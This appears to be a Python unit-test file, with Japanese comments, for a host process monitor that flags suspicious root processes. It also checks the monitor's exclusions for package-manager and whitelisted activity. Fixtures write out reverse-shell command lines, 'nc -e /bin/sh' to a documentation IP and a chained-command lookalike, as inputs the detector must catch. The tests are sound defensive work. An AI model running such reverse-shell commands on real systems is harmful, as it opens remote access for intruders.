import threading
import unittest
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import psutil

from loki_protection.process_context import ProcessContext
from loki_protection.process_monitor import ProcessMonitor


def _proc(pid, name, uid, cmdline=None, ppid=1, exe=..., euid=None):
    # 既定では「実体を持つ普通のプロセス」を模して/usr/bin/<name>を入れる。
    # カーネルスレッド(exeなし)を模したいテストは明示的に exe=None / "" を渡す。
    if exe is ...:
        exe = f"/usr/bin/{name}"
    info = {
        "pid": pid,
        "name": name,
        "uids": SimpleNamespace(real=uid, effective=uid if euid is None else euid),
        "cmdline": cmdline or [name],
        "ppid": ppid,
        "exe": exe,
    }
    return SimpleNamespace(info=info)


def _make_monitor(**process_overrides):
    config = {
        "scan_interval_sec": 1,
        "process": {
            "enabled": True,
            "suspicious_names": ["nc", "bash", "python3"],
            "log_all_root_spawns": True,
            "alert_on_suspicious_only": True,
            "ignore_paths": [],
            "ignore_cmdline_substrings": [],
            **process_overrides,
        },
    }
    alert_manager = MagicMock()
    stop_event = threading.Event()
    monitor = ProcessMonitor(config, alert_manager, stop_event, logger=None)
    return monitor, alert_manager


class ProcessMonitorTest(unittest.TestCase):
    def test_baseline_scan_does_not_alert(self):
        monitor, alert_manager = _make_monitor()
        procs = [_proc(100, "sshd", 0), _proc(101, "nginx", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_kernel_thread_child_of_kthreadd_ignored(self):
        # kworker等はkthreadd(PID 2)の子として大量に生成・消滅するため、
        # 監視対象から除外してノイズにしない(2026-09-19)。
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(150, "kworker/9:3", 0, ppid=2, exe=None)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()
        self.assertNotIn(150, monitor._known_pids)

    def test_process_without_backing_executable_ignored(self):
        # udev-worker・systemd-userwork等、kthreadd直下ではないが実行ファイルの実体を
        # 持たない短命なワーカーも同様にノイズになるため除外する(2026-09-19)。
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(151, "(udev-worker)", 0, ppid=99999, exe="")]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_child_of_systemd_udevd_ignored_even_with_real_exe(self):
        # root権限で読むとudev-worker/systemd-userworkのexeは実在するバイナリを指す
        # (systemd-udevd/systemd-userdbdの正当な子)ため、exeの有無では判別できず
        # 親プロセス名で判定する必要がある(2026-09-19)。
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [
            _proc(160, "(udev-worker)", 0, ppid=99999, exe="/usr/bin/udevadm", cmdline=["(udev-worker)"])
        ]
        fake_parent = SimpleNamespace(name=lambda: "systemd-udevd")
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs), patch(
            "loki_protection.process_monitor.psutil.Process", return_value=fake_parent
        ):
            monitor._scan()
        alert_manager.alert.assert_not_called()
        self.assertIn(160, monitor._known_pids)

    def test_child_of_unrelated_parent_still_alerts(self):
        # 親が監視対象外の名前なら、これまで通り通知されること(回帰確認)。
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(161, "cron", 0, ppid=99999)]
        fake_parent = SimpleNamespace(name=lambda: "bash")
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs), patch(
            "loki_protection.process_monitor.psutil.Process", return_value=fake_parent
        ):
            monitor._scan()
        alert_manager.alert.assert_called_once()

    def test_noisy_parent_lookup_failure_does_not_crash(self):
        # 親が既に終了している等でpsutil.Process()が例外を投げても、
        # スキャン全体が落ちずに通常通り通知されること。
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(162, "cron", 0, ppid=99999)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs), patch(
            "loki_protection.process_monitor.psutil.Process", side_effect=psutil.NoSuchProcess(99999)
        ):
            monitor._scan()
        alert_manager.alert.assert_called_once()

    def test_new_non_root_process_ignored(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(200, "firefox", 1000)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_new_root_process_logs_info_event(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(300, "cron", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_called_once()
        kwargs = alert_manager.alert.call_args.kwargs
        self.assertEqual(kwargs["severity"], "info")
        self.assertEqual(kwargs["event_type"], "root_process_spawn")

    def test_suspicious_root_process_triggers_critical_alert(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(400, "nc", 0, cmdline=["/bin/nc", "-e", "/bin/sh", "198.51.100.1", "4444"])]
        # 終了済みのプロセスには kill を勧めないため、動作中（調べられる）ものとして検知させる
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            with patch("loki_protection.process_monitor.collect_context", return_value=ProcessContext(running=True)):
                monitor._scan()

        self.assertEqual(alert_manager.alert.call_count, 2)  # info(全記録) + critical(不審)
        severities = [c.kwargs["severity"] for c in alert_manager.alert.call_args_list]
        self.assertIn("critical", severities)

        critical_call = next(c for c in alert_manager.alert.call_args_list if c.kwargs["severity"] == "critical")
        self.assertIn("kill -9 400", critical_call.kwargs["details"]["recommended_action"])

    def test_known_pid_not_realerted(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(500, "cron", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.reset_mock()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_suid_escalated_process_is_audited(self):
        # suidバイナリ経由の昇格はreal UIDが一般ユーザーのままeffective UIDだけが
        # rootになる。realだけを見ると監査をすり抜けるため、euid=0も対象とする。
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(800, "bash", 1000, euid=0, cmdline=["bash", "-p"])]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()

        severities = [c.kwargs["severity"] for c in alert_manager.alert.call_args_list]
        self.assertIn("critical", severities)

    def test_dead_pid_pruned_from_known_pids(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(600, "cron", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        self.assertIn(600, monitor._known_pids)
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        self.assertNotIn(600, monitor._known_pids)


class ProcessMonitorOwnUfwStatusTest(unittest.TestCase):
    """許可フローの回収が毎分実行する `ufw status numbered` を不審プロセスにしない（2026-10-04）。"""

    def _criticals(self, procs, **overrides):
        monitor, alert_manager = _make_monitor(**overrides)
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        return [c.kwargs for c in alert_manager.alert.call_args_list if c.kwargs["severity"] == "critical"]

    def test_ufw_status_numbered_via_python3_is_not_critical_even_with_empty_ignore_config(self):
        procs = [
            _proc(
                900, "python3", 0, exe="/usr/bin/python3.14",
                cmdline=["/usr/bin/python3", "/usr/sbin/ufw", "status", "numbered"],
            )
        ]
        self.assertEqual(self._criticals(procs, ignore_cmdline_substrings=[]), [])

    def test_lookalike_cmdlines_are_still_critical(self):
        for cmdline in (
            ["bash", "-c", "/usr/bin/python3 /usr/sbin/ufw status numbered; nc -e /bin/sh x 1"],
            ["/usr/bin/python3", "/usr/sbin/ufw", "disable"],
            ["/usr/bin/python3", "/usr/sbin/ufw", "status", "numbered", "x"],
        ):
            with self.subTest(cmdline=cmdline):
                procs = [_proc(901, cmdline[0].rsplit("/", 1)[-1], 0, cmdline=cmdline)]
                self.assertEqual(len(self._criticals(procs)), 1)

    def test_same_cmdline_from_unexpected_executable_is_still_critical(self):
        procs = [
            _proc(
                902, "python3", 0, exe="/tmp/evil/python3",
                cmdline=["/usr/bin/python3", "/usr/sbin/ufw", "status", "numbered"],
            )
        ]
        self.assertEqual(len(self._criticals(procs)), 1)


class ProcessMonitorPackageManagementTest(unittest.TestCase):
    """apt/dpkg/自動更新が起動するメンテナンススクリプトをCriticalにしない（INC-20260921-001、
    2026-10-05に再発）。ただし判定は「rootで動く信頼できる更新プロセスの子孫」に限る。"""

    def _tree(self, nodes):
        """nodes: {pid: (ppid, cmdline, exe, euid)} から psutil.Process の差し替えを作る。"""
        def factory(pid):
            if pid not in nodes:
                raise psutil.NoSuchProcess(pid)
            ppid, cmdline, exe, euid = nodes[pid]
            return SimpleNamespace(
                uids=lambda: SimpleNamespace(real=euid, effective=euid),
                name=lambda: (exe or "").rsplit("/", 1)[-1],
                cmdline=lambda: cmdline,
                exe=lambda: exe,
                ppid=lambda: ppid,
            )
        return factory

    def _criticals(self, proc, nodes, script_protected=True):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[proc]), patch(
            "loki_protection.process_monitor.psutil.Process", side_effect=self._tree(nodes)
        ), patch("loki_protection.process_monitor._script_is_root_protected", return_value=script_protected):
            monitor._scan()
        return [c.kwargs for c in alert_manager.alert.call_args_list if c.kwargs["severity"] == "critical"]

    DPKG = (1, ["/usr/bin/dpkg", "--configure", "-a"], "/usr/bin/dpkg", 0)

    def test_maintainer_script_under_dpkg_is_not_critical(self):
        nodes = {
            500: self.DPKG,
            501: (500, ["/bin/sh", "/var/lib/dpkg/info/python3.postinst", "configure"], "/usr/bin/dash", 0),
        }
        proc = _proc(502, "python3", 0, ppid=501, exe="/usr/bin/python3.14",
                     cmdline=["/usr/bin/python3", "/usr/bin/py3compile", "-p", "theharvester"])
        self.assertEqual(self._criticals(proc, nodes), [])

    def test_grandchild_deep_in_the_update_tree_is_not_critical(self):
        nodes = {
            500: (1, ["/bin/bash", "/usr/local/sbin/kali-auto-update.sh"], "/usr/bin/bash", 0),
            501: (500, ["apt-get", "-y", "dist-upgrade"], "/usr/bin/apt-get", 0),
            502: (501, ["/usr/bin/dpkg", "--unpack"], "/usr/bin/dpkg", 0),
            503: (502, ["/bin/sh", "/etc/grub.d/10_linux"], "/usr/bin/dash", 0),
        }
        proc = _proc(504, "sh", 0, ppid=503, exe="/usr/bin/dash", cmdline=["sh", "-c", "grub-probe"])
        self.assertEqual(self._criticals(proc, nodes), [])

    def test_trusted_system_script_itself_is_not_critical(self):
        proc = _proc(600, "bash", 0, ppid=1, exe="/usr/bin/bash",
                     cmdline=["/bin/bash", "-e", "/usr/lib/php/sessionclean"])
        self.assertEqual(self._criticals(proc, {}), [])

    def test_trusted_script_name_is_not_enough_when_the_file_is_not_root_protected(self):
        proc = _proc(601, "bash", 0, ppid=1, exe="/usr/bin/bash",
                     cmdline=["/bin/bash", "-e", "/usr/lib/php/sessionclean"])
        self.assertEqual(len(self._criticals(proc, {}, script_protected=False)), 1)

    def test_unrelated_parent_chain_is_still_critical(self):
        nodes = {700: (1, ["/usr/sbin/sshd"], "/usr/sbin/sshd", 0)}
        proc = _proc(701, "bash", 0, ppid=700, exe="/usr/bin/bash", cmdline=["bash", "-i"])
        self.assertEqual(len(self._criticals(proc, nodes)), 1)

    def test_orphan_with_unreadable_parent_is_still_critical(self):
        proc = _proc(702, "nc", 0, ppid=9999, exe="/usr/bin/nc", cmdline=["nc", "-e", "/bin/sh", "x", "1"])
        self.assertEqual(len(self._criticals(proc, {})), 1)

    def test_dpkg_named_process_from_another_executable_is_not_trusted(self):
        nodes = {800: (1, ["/usr/bin/dpkg"], "/tmp/evil/dpkg", 0)}
        proc = _proc(801, "bash", 0, ppid=800, exe="/usr/bin/bash", cmdline=["bash", "-i"])
        self.assertEqual(len(self._criticals(proc, nodes)), 1)

    def test_non_root_ancestor_is_not_trusted(self):
        nodes = {900: (1, ["/usr/bin/apt-get", "update"], "/usr/bin/apt-get", 1000)}
        proc = _proc(901, "bash", 0, ppid=900, exe="/usr/bin/bash", cmdline=["bash", "-i"], euid=0)
        self.assertEqual(len(self._criticals(proc, nodes)), 1)

    def test_info_log_is_kept_for_trusted_activity(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        proc = _proc(1000, "bash", 0, ppid=1, exe="/usr/bin/bash", cmdline=["/bin/bash", "/usr/lib/apt/apt.systemd.daily"])
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[proc]), patch(
            "loki_protection.process_monitor._script_is_root_protected", return_value=True
        ):
            monitor._scan()
        types = [c.kwargs["event_type"] for c in alert_manager.alert.call_args_list]
        self.assertEqual(types, ["root_process_spawn"])


class ProcessMonitorMutualWhitelistTest(unittest.TestCase):
    """T4-1: Loki Hearing (ai-edr) 等との相互誤検知を避ける除外設定。"""

    def test_ignored_cmdline_substring_suppresses_critical_but_keeps_info_log(self):
        monitor, alert_manager = _make_monitor(ignore_cmdline_substrings=["ai-edr"])
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        # suspicious_names の python3 に一致するが、ai-edr の正当なcmdlineなので除外される
        procs = [_proc(700, "python3", 0, cmdline=["python3", "/opt/ai-edr/main.py"])]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()

        # log_all_root_spawns によるinfoログは無害なので継続する
        alert_manager.alert.assert_called_once()
        kwargs = alert_manager.alert.call_args.kwargs
        self.assertEqual(kwargs["event_type"], "root_process_spawn")
        self.assertEqual(kwargs["severity"], "info")

    def test_ignored_exe_path_suppresses_critical(self):
        monitor, alert_manager = _make_monitor(ignore_paths=["/opt/ai-edr"])
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(701, "python3", 0, cmdline=["python3", "main.py"], exe="/opt/ai-edr/venv/bin/python3")]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()

        severities = [c.kwargs["severity"] for c in alert_manager.alert.call_args_list]
        self.assertNotIn("critical", severities)

    def test_non_ignored_suspicious_process_still_alerts_critical(self):
        # 除外設定があっても、無関係な不審プロセスは従来通りCritical判定されること（回帰確認）
        monitor, alert_manager = _make_monitor(ignore_cmdline_substrings=["ai-edr"])
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(702, "nc", 0, cmdline=["/bin/nc", "-e", "/bin/sh", "198.51.100.1", "4444"])]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()

        severities = [c.kwargs["severity"] for c in alert_manager.alert.call_args_list]
        self.assertIn("critical", severities)

    def test_specific_absolute_path_entry_does_not_become_evasion_shortcut(self):
        # README推奨通り、ignore_cmdline_substrings にはエントリポイントの絶対パスを
        # 指定すべきで、ベアなファイル名（例:"main.py"）を使うと攻撃者が
        # python3 /tmp/main.py のような無害に見えるcmdlineで検知を回避できてしまう。
        # 具体的な絶対パスを使えば、無関係な場所で同名スクリプトを実行しても
        # 除外されず、従来通りCritical判定されることを確認する。
        monitor, alert_manager = _make_monitor(ignore_cmdline_substrings=["/opt/ai-edr/main.py"])
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(703, "python3", 0, cmdline=["python3", "/tmp/main.py"])]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()

        severities = [c.kwargs["severity"] for c in alert_manager.alert.call_args_list]
        self.assertIn("critical", severities)


if __name__ == "__main__":
    unittest.main()
